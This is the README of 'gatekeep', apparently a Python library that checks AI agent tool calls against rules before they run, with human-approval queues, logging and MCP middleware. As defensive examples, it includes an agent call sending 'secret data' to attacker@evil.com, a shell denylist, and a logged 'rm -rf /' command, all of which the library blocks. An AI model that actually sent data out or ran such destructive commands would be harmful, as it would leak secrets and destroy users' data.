# gatekeep

**Attach enforceable rules to agent tool calls — evaluated *before* the tool executes.**

---

## The problem

Agent observability tools work *after the fact*: replay logs, inspect traces, audit what the agent did. By the time you see a problem, the damage is done — the file was deleted, the email was sent, the API was hit.

`gatekeep` moves the check *before execution*. You define rules in plain Python, attach them to tool functions, and the library intercepts every call. If a rule fails, the call is blocked (or routed to a human for approval, or logged) before the underlying tool runs. Think `assert()`, but for live agent tool calls instead of static code.

---

## Quick start

```python
from gatekeep import contract, require, forbid, always_check

@contract(policy="ask-human")
def send_email(to, body):
    require(lambda: to.endswith("@company.com"))
    always_check("human approval required for all outbound email")
```

When an agent calls `send_email("attacker@evil.com", "secret data")`:

```
[BLOCKED] send_email(to='attacker@evil.com', body='secret data')
  Rule   : require
  Check  : lambda: to.endswith("@company.com")
  Args   : {'to': 'attacker@evil.com', 'body': 'secret data'}
  Decision: blocked by policy
```

The function body never runs. The event is logged.

---

## How it works

```
Agent calls tool
      │
      ▼
 ┌────────────────────────────────────┐
 │  gatekeep interceptor              │
 │                                    │
 │  1. match contract for tool name   │
 │  2. run require() / forbid() rules │
 │  3. apply policy:                  │
 │       block     → raise error      │
 │       ask-human → prompt & wait    │
 │       monitor   → log, allow       │
 │  4. (if allowed) execute tool      │
 │  5. emit event to JSON Lines log   │
 └────────────────────────────────────┘
      │
      ▼
 Tool executes (or doesn't)
```

- **`require(fn)`** — rule fails if `fn()` is falsy.
- **`forbid(fn)`** — rule fails if `fn()` is truthy.
- **`always_check(description)`** — unconditionally triggers the configured policy. Use this as the readable way to say "always ask a human before this runs." Equivalent to `forbid(lambda: True)` but far more legible.
- Rules are plain Python callables — no DSL, no parser, no magic syntax.
- Stack as many rules as you like; they evaluate in order and short-circuit on first failure.

---

## Policies

| Policy | Behavior |
|--------|----------|
| `block` | Raise `ContractViolationError`, do not execute the tool. |
| `ask-human` | Prompt for `y/n` (sync) or queue for external review (async); proceed only if approved. |
| `monitor` | Log the violation and allow execution anyway (audit mode). |

```python
@contract(policy="block")
def write_file(path, content):
    require(lambda: path.startswith("/tmp/sandbox"))

@contract(policy="ask-human")
def send_email(to, subject, body):
    require(lambda: to.endswith("@company.com"))
    always_check("human approval required for all outbound email")

@contract(policy="monitor")
def read_file(path):
    forbid(lambda: "/secrets/" in path)
```

---

## Ask-human: sync mode

By default, `ask-human` prompts interactively at the terminal. It is safe to use in non-interactive environments — it does **not** block forever.

**Behavior when stdin is not a terminal:**

```
[ASK-HUMAN] send_email(to='alice@company.com', ...)
  Rule   : always_check
  Check  : human approval required for all outbound email
  Decision: deny (stdin is not a TTY — reason: non_tty_stdin)
```

The denial is recorded in the event log with an explicit `reason` field:

```json
{"event": "denied", "tool": "send_email", ..., "reason": "non_tty_stdin"}
{"event": "denied", "tool": "send_email", ..., "reason": "approval_timeout"}
```

**Configure the behavior:**

```python
from gatekeep.policies import configure_ask_human

# 10-second timeout; approve automatically on timeout (e.g. in staging)
configure_ask_human(timeout=10, timeout_decision="approve", non_tty_decision="deny")

# Disable timeout entirely (interactive sessions only)
configure_ask_human(timeout=None)
```

| Setting | Default | Options |
|---------|---------|---------|
| `timeout` | `30.0` seconds | Any float, or `None` to disable |
| `timeout_decision` | `"deny"` | `"deny"` or `"approve"` |
| `non_tty_decision` | `"deny"` | `"deny"` or `"approve"` |

---

## Ask-human: async mode (v2.1)

In production agent systems the agent shouldn't block at a terminal prompt. Async mode queues the call for external review, raises `PendingApprovalError` immediately, and lets the agent continue doing other work. When a human approves or denies, the agent wakes up and executes (or skips) the call.

```python
from gatekeep import contract, always_check
from gatekeep.approval import ApprovalQueue, ApprovalServer
from gatekeep.approval.channels import CLIChannel, SlackWebhookChannel
from gatekeep.policies import configure_ask_human

# 1. Set up the queue and notification channels
queue = ApprovalQueue()
server = ApprovalServer(queue, host="localhost", port=8080)
server.start()

configure_ask_human(
    mode="async",
    queue=queue,
    channels=[
        CLIChannel(),
        SlackWebhookChannel(
            webhook_url="https://hooks.slack.com/services/...",
            server_base_url=server.base_url(),
        ),
    ],
    server_base_url=server.base_url(),
)

# 2. Define a tool as usual
@contract(policy="ask-human")
def send_report(to, subject):
    always_check("human approval required before sending any report")
    return f"report sent to {to}"

# 3. Agent calls the tool — gets PendingApprovalError immediately (does NOT block)
from gatekeep.approval import PendingApprovalError

pending = None
try:
    send_report(to="cto@company.com", subject="Q4 numbers")
except PendingApprovalError as e:
    pending = e
    print(f"Request queued: {e.request_id}")

# 4. Agent does other work while waiting...
fetch_metrics()
generate_pdf()

# 5. When ready, wait for the human decision (blocks until resolved or timeout)
decision = pending.wait(timeout=300)   # "approved", "denied", or None (timeout)

# 6. Execute the approved call
if decision == "approved":
    result = pending.execute()
```

### PendingApprovalError API

| Method | Returns | Description |
|--------|---------|-------------|
| `e.request_id` | `str` | Unique ID for this pending request |
| `e.request` | `ApprovalRequest` | Full metadata (tool, args, status, timestamps) |
| `e.wait(timeout=None)` | `str \| None` | Block until resolved; returns `"approved"`, `"denied"`, or `None` on timeout |
| `e.execute()` | `Any` | Re-run the original call with contract checks bypassed; only valid after `"approved"` |
| `e.is_resolved()` | `bool` | Non-blocking check whether a decision has arrived |

### Resolving requests

**Via queue (in-process):**
```python
queue.resolve(
    request_id,
    "approved",              # or "denied"
    resolver="cfo@company.com",
    channel="slack",
    notes="Looks good — send it",
)
```

**Via HTTP server:**
```bash
# Approve
curl -X POST "http://localhost:8080/approve/req_abc123?approver=alice"

# Deny
curl -X POST "http://localhost:8080/deny/req_abc123?approver=alice"

# List all pending
curl http://localhost:8080/pending

# Check one request
curl http://localhost:8080/status/req_abc123
```

**Via CLI:**
```bash
python -m gatekeep pending --server http://localhost:8080
python -m gatekeep approve req_abc123 --server http://localhost:8080 --approver alice
python -m gatekeep deny   req_abc123 --server http://localhost:8080 --approver alice
```

### Notification channels

When a request is queued, gatekeep notifies all configured channels. Channel failures are caught and logged to stderr — they never prevent the `PendingApprovalError` from being raised.

**CLIChannel** — prints to stderr immediately:
```
════════════════════════════════════════════
  [APPROVAL PENDING]  send_report
════════════════════════════════════════════
  Tool      : send_report
  Check     : human approval required before sending any report
  Request ID: req_abc123def456

  Approve:  curl -X POST "http://localhost:8080/approve/req_abc123def456?approver=you"
  Deny:     curl -X POST "http://localhost:8080/deny/req_abc123def456?approver=you"
════════════════════════════════════════════
```

**SlackWebhookChannel** — posts a rich message to Slack with clickable approve/deny links:
```python
from gatekeep.approval.channels import SlackWebhookChannel

channel = SlackWebhookChannel(
    webhook_url="https://hooks.slack.com/services/T.../B.../...",
    server_base_url="http://your-host:8080",   # optional: for clickable links in Slack
)
```

Setup: create a Slack app → enable Incoming Webhooks → add a webhook to your channel → copy the URL.

### ApprovalServer

`ApprovalServer` runs a lightweight HTTP server in a daemon thread. No external dependencies — uses stdlib `http.server`.

```python
server = ApprovalServer(queue, host="localhost", port=8080)
server.start()
# ...
server.stop()

# Or use as a context manager:
with ApprovalServer(queue, port=8080) as server:
    configure_ask_human(mode="async", queue=queue, server_base_url=server.base_url())
    # ...
```

| Endpoint | Method | Description |
|----------|--------|-------------|
| `/pending` | GET | List all pending requests as JSON |
| `/approve/{id}` | GET, POST | Approve a request (`?approver=name` optional) |
| `/deny/{id}` | GET, POST | Deny a request (`?approver=name` optional) |
| `/status/{id}` | GET | Get full request metadata as JSON |

### Persistent approval store

To survive process restarts and keep a durable record of all approvals:

```python
from gatekeep.approval import ApprovalQueue, LocalApprovalStore

store = LocalApprovalStore("~/.gatekeep/approvals.jsonl")
queue = ApprovalQueue(store=store)
```

Every status change (submit, approve, deny) is written atomically to the store file. Note: the in-process `threading.Event` is not persisted — if the process restarts, pending requests lose their event and cannot be woken. This is a known v2.1 limitation.

### Run the async demo

```bash
python examples/async_demo.py
```

Shows the full async flow: setup → agent calls tool → `PendingApprovalError` → agent does other work → background thread approves → `wait()` → `execute()` → audit trail.

---

## Running in non-interactive environments

See [Ask-human: sync mode](#ask-human-sync-mode) above for timeout/non-TTY options, or use [async mode](#ask-human-async-mode-v21) for production agent deployments where you want external approval workflows.

---

## Observability (v2.4)

gatekeep ships a built-in log viewer so you can inspect, summarise, and report on the event log without reading raw JSONL.

### CLI table view

```bash
# Show the 50 most-recent events (default)
python -m gatekeep log

# Show the last 200 events for one tool
python -m gatekeep log --n 200 --tool send_email

# Show only blocked events
python -m gatekeep log --event blocked

# Use a non-default log file
python -m gatekeep log --path /var/log/myapp/contracts.jsonl
```

Sample output:
```
TIME      EVENT       TOOL                      RULE                                  APPROVER
────────────────────────────────────────────────────────────────────────────────────────────────
10:00:00  allowed     shell_execute
10:00:01  blocked     shell_execute             command is on the denylist
10:00:03  approved    send_email                human approval required               alice@corp
10:00:04  pending     send_report               needs review before sending
```

### Aggregate stats

```bash
python -m gatekeep stats
python -m gatekeep stats --path /var/log/myapp/contracts.jsonl
```

Reports:
- **Summary**: total events, time range, overall block rate, approval response time (avg/min/max)
- **Per-tool breakdown**: calls, blocked+denied count, block%, approved count, event-type breakdown
- **Most-triggered rules**: top 10 rule descriptions by frequency

### HTML report

```bash
python -m gatekeep report
python -m gatekeep report --output my_report.html
```

Generates a single self-contained HTML file (no CDN, no external dependencies — safe to open as `file://`). Contains:
- Summary cards: total events, unique tools, block rate, avg approval time
- Per-tool breakdown table with a colour-coded block-rate bar
- Most-triggered rules table
- Approval response time stats (if async approvals exist)
- Full searchable/filterable event log table

### Python API

The viewer can also be used directly from Python:

```python
from gatekeep.viewer import load_events, compute_stats, render_stats_cli, render_html

events = load_events()          # reads ~/.gatekeep/events.jsonl by default
stats  = compute_stats(events)

print(render_stats_cli(stats))  # ANSI table to stdout

# Write an HTML report
with open("report.html", "w") as f:
    f.write(render_html(events, stats))
```

`EventStats` fields:

| Field | Type | Description |
|-------|------|-------------|
| `total` | `int` | Total event count |
| `event_counts` | `Dict[str, int]` | Counts by event type |
| `per_tool` | `Dict[str, ToolStats]` | Per-tool aggregate (see below) |
| `top_rules` | `List[Tuple[str, str, int]]` | `(rule_desc, rule_type, count)` sorted by count |
| `approval_times` | `List[float]` | Seconds from `pending` to `approved`/`denied` (matched pairs) |
| `time_range` | `Tuple[str, str]` | ISO timestamps of first and last event |

`ToolStats` fields:

| Field | Type | Description |
|-------|------|-------------|
| `tool` | `str` | Tool name |
| `total` | `int` | Total events for this tool |
| `blocked_total` | `int` | `blocked` + `denied` count |
| `block_rate` | `float` | `blocked_total / total` |
| `get(event_type)` | `int` | Count for any specific event type |

---

## MCP integration

`gatekeep` ships a middleware adapter for MCP (Model Context Protocol) tool calls. Define contracts for tool names; the middleware enforces them on every `tools/call` before the handler runs.

```python
from gatekeep import contract, forbid, require, always_check
from gatekeep.mcp import MCPContractMiddleware

DENYLIST = {"rm", "sudo", "chmod"}

@contract(policy="block")
def shell_execute(command):
    forbid(lambda: command.split()[0] in DENYLIST)

# Wire up the middleware
mw = MCPContractMiddleware()
mw.register_handler("shell_execute", real_shell_handler)

# In your MCP tools/call handler:
result = mw.dispatch(tool_name, arguments)
```

See [`examples/mcp_server.py`](examples/mcp_server.py) for a complete toy server with three tools.

---

## Run the demos

```bash
# Clone and install (no dependencies required)
git clone https://github.com/PLACEHOLDER/gatekeep
cd gatekeep
pip install -e .

# Sync demo — 6 scenarios, scenario 6 asks for live approval
python examples/demo.py

# Async demo — full async approval queue flow
python examples/async_demo.py
```

---

## Event log

Every call (allowed, blocked, approved, denied, monitored, pending) appends a JSON Lines record to `~/.gatekeep/events.jsonl`.

**Sync events:**
```jsonl
{"timestamp":"2024-01-01T00:00:00Z","event":"allowed","tool":"shell_execute","call_args":{"command":"ls /tmp"}}
{"timestamp":"2024-01-01T00:00:01Z","event":"blocked","tool":"shell_execute","call_args":{"command":"rm -rf /"},"rule_type":"forbid","rule_desc":"command is on the denylist"}
{"timestamp":"2024-01-01T00:00:02Z","event":"denied","tool":"send_email","call_args":{...},"reason":"non_tty_stdin"}
```

**Async events (v2.1):**
```jsonl
{"timestamp":"2024-01-01T00:00:03Z","event":"pending","tool":"send_report","call_args":{"to":"cto@company.com","subject":"Q4 numbers"},"rule_type":"always_check","rule_desc":"human approval required"}
{"timestamp":"2024-01-01T00:01:15Z","event":"approved","tool":"send_report","call_args":{"to":"cto@company.com","subject":"Q4 numbers"},"approver":"cfo@company.com","channel":"slack","rule_type":"always_check","rule_desc":"human approval required"}
```

New fields in v2.1:

| Field | When present | Description |
|-------|-------------|-------------|
| `approver` | approved / denied async events | Who resolved the request |
| `channel` | approved / denied async events | How the resolution arrived (`"slack"`, `"cli"`, `"api"`) |
| `rule_type` | blocked / pending / approved / denied | `"require"`, `"forbid"`, or `"always_check"` |
| `rule_desc` | blocked / pending / approved / denied | Human-readable rule description |
| `reason` | sync denied events | `"non_tty_stdin"` or `"approval_timeout"` |

Customize the log path:

```python
from gatekeep import configure_logger
configure_logger(log_path="/var/log/myapp/contracts.jsonl")
```

---

## Project structure

```
gatekeep/
├── core.py              # @contract, require(), forbid(), always_check(), registry
├── policies.py          # block / ask-human (sync+async) / monitor implementations
├── events.py            # EventLogger, JSON Lines emission
├── storage.py           # StorageBackend ABC + LocalFileBackend
├── viewer.py            # load_events, compute_stats, render_table, render_html
├── __main__.py          # python -m gatekeep CLI (approval + observability)
├── mcp/
│   └── middleware.py    # MCPContractMiddleware
└── approval/
    ├── queue.py         # ApprovalQueue, PendingApprovalError, ApprovalRequest
    ├── store.py         # LocalApprovalStore (durable approval records)
    ├── server.py        # ApprovalServer (HTTP approve/deny endpoints)
    └── channels/
        ├── base.py      # NotificationChannel ABC
        ├── cli.py       # CLIChannel (stderr)
        └── slack.py     # SlackWebhookChannel (incoming webhook)

examples/
├── mcp_server.py        # Toy MCP server (shell, file, email tools)
├── demo.py              # Scripted sync agent demo
└── async_demo.py        # Async approval queue demo

tests/
├── test_core.py
├── test_events.py
├── test_mcp.py
├── test_approval_queue.py
├── test_approval_server.py
├── test_channels.py
├── test_async_policy.py
└── test_viewer.py
```

---

## What this is NOT (planned for later)

These are deliberate exclusions, not oversights:

- **Multi-agent contract sharing** — single-agent / single-process scope for now.
- **Hosted dashboard** — the CLI log viewer and HTML report (`python -m gatekeep log/stats/report`) are built. A live hosted web dashboard is still out of scope.
- **LangChain / LangGraph adapters** — MCP only in v2.1; LangChain wrapper planned for v2.3.
- **TypeScript port** — Python only.
- **Custom rule DSL** — lambdas and named functions only.
- **Cross-process event wakeup** — if a process restarts with pending async approvals, `wait()` cannot be resumed. Resolving via HTTP still writes to the store but the in-process event is lost.

---

## Python compatibility

Requires Python ≥ 3.9. Tested on Python 3.9.6. No runtime dependencies.

---

## License

MIT
